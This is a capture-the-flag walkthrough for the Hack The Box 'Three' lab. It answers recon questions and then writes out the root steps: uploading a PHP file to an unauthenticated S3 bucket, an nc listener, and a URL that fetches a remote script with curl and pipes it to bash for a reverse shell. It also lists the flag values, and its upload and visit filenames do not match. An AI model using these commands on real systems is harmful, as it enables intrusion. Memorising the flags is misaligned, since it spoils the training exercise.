# Hack The Box - Starting Point - Three


## How many TCP ports are open?

- Answer: 2

## What is the domain of the email address provided in the "Contact" section of the website?

- Answer: thetoppers.htb

## In the absence of a DNS server, which Linux file can we use to resolve hostnames to IP addresses in order to be able to access the websites that point to those hostnames?

- Answer: /etc/hosts

## Which sub-domain is discovered during further enumeration?

- Answer: s3.thetoppers.htb

## Which service is running on the discovered sub-domain?

- Answer: Amazon S3

## Which command line utility can be used to interact with the service running on the discovered sub-domain?

- Answer: awscli

## Which command is used to set up the AWS CLI installation?

- Answer: aws configure

## What is the command used by the above utility to list all of the S3 buckets?

- Answer: aws s3 ls

## This server is configured to run files written in what web scripting language?

- Answer: PHP

## Root Flag

Visit http://s3.thetoppers.htb/?echo%20%22Hello%22

Grab the ID: bcaf1ffd86f41161ca5fb16fd081034f

- Command: aws configure 

Enter the ID in the command below others just ENTER

- Command ( HOST ): aws --endpoint-url http://s3.thetoppers.htb s3 ls s3://thetoppers.htb --no-sign-request

- Command ( HOST ): aws --endpoint-url http://s3.thetoppers.htb s3 cp test.php s3://thetoppers.htb/shell.php --no-sign-request

- Command ( HOST ): nc -lvnp 4444

Visit http://thetoppers.htb/test.php?cmd=curl%2010.10.16.56:8000/rev.sh|bash

- Answer: a980d99281a28d638ac68b9bf9453c2b
